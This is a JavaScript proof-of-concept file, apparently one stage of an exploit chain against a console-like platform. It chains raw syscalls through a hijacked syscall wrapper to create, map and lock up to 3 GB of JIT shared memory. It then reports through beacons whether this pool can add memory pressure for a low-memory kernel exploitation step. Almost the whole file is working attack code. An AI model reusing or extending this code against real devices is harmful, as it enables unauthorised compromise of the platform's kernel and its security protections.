// Exotic pressure via jitshm (JIT executable memory) — a pool SEPARATE from the 1.15GB flexible-memory cap.
// Per chunk: jitshm_create(0, CH, prot) -> fd, then mmap(fd) and mlock to force physical. Count until failure.
// If jitshm yields GBs, stack it with the 1.15GB anon for the S1 vm_lowmem drain. Beacons: JSHM.

const SYS_JITSHM_CREATE = 0x215, SYS_MMAP = 0x1dd, SYS_MLOCK = 0xcb;
const CH = 0x8000000n;        // 128 MB
const CHMB = 128;
const NJ = 24;                // up to 3 GB of jitshm

function j_sc(id, a = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: a }; }

let js = null;

function poc_run() {
  const calls = []; const push = (c) => { calls.push(c); return calls.length - 1; };
  const rec = [];
  for (let i = 0; i < NJ; i++) {
    const cr = j_sc(SYS_JITSHM_CREATE, [0, CH, 3]);                 // create -> fd
    const mm = j_sc(SYS_MMAP, [0, CH, 3, 0x1, 0, 0]);              // mmap(fd, RW, MAP_SHARED); fd via forward arg4
    const ml = j_sc(SYS_MLOCK, [0, CH]);
    cr.forward = [{ to: mm, arg: 4 }];                              // jitshm fd -> mmap arg4
    mm.forward = [{ to: ml, arg: 0 }];                             // mmap addr -> mlock arg0
    rec.push({ cr: push(cr), mm: push(mm), ml: push(ml) });
  }
  js = { rec };
  return calls;
}

function j_i32(s) { return stage_view.getInt32(RESULT_OFF + s * 8, true); }
function j_u64(s) { return stage_view.getBigUint64(RESULT_OFF + s * 8, true); }

function poc_main() {
  if (!js) { beacon('JSHM', 'state missing'); flush_beacons(); return; }
  let crOk = 0, mmOk = 0, mlOk = 0, firstFail = -1;
  const detail = [];
  for (let i = 0; i < js.rec.length; i++) {
    const r = js.rec[i];
    const fd = j_i32(r.cr + 1);
    const addr = j_u64(r.mm + 1);
    const ml = j_i32(r.ml + 1);
    const cok = fd >= 0, mok = !(addr > 0xffffffffffff0000n), lok = ml === 0;
    if (cok) crOk++; if (mok) mmOk++; if (lok) mlOk++;
    if (!(cok && mok && lok) && firstFail < 0) firstFail = i;
    if (i < 3 || !(cok && mok && lok)) detail.push(`c${i}:fd=${fd} mmap=0x${addr.toString(16).slice(-8)} ml=${ml}`);
  }
  beacon('JSHM', `jitshm create_ok=${crOk} mmap_ok=${mmOk} mlock_ok=${mlOk} of ${NJ} | firstFail=${firstFail}`);
  flush_beacons();
  beacon('JSHM', `detail: ${detail.slice(0, 6).join(' | ')}`);
  flush_beacons();
  const backedMB = mlOk * CHMB;
  beacon('JSHM', `VERDICT jitshm wired ~${backedMB}MB. ${backedMB > 512 ? 'SEPARATE POOL -> stack with 1.15GB anon for more S1 drain pressure' : 'small/shared -> jitshm not a useful extra lever'}`);
  flush_beacons();
}
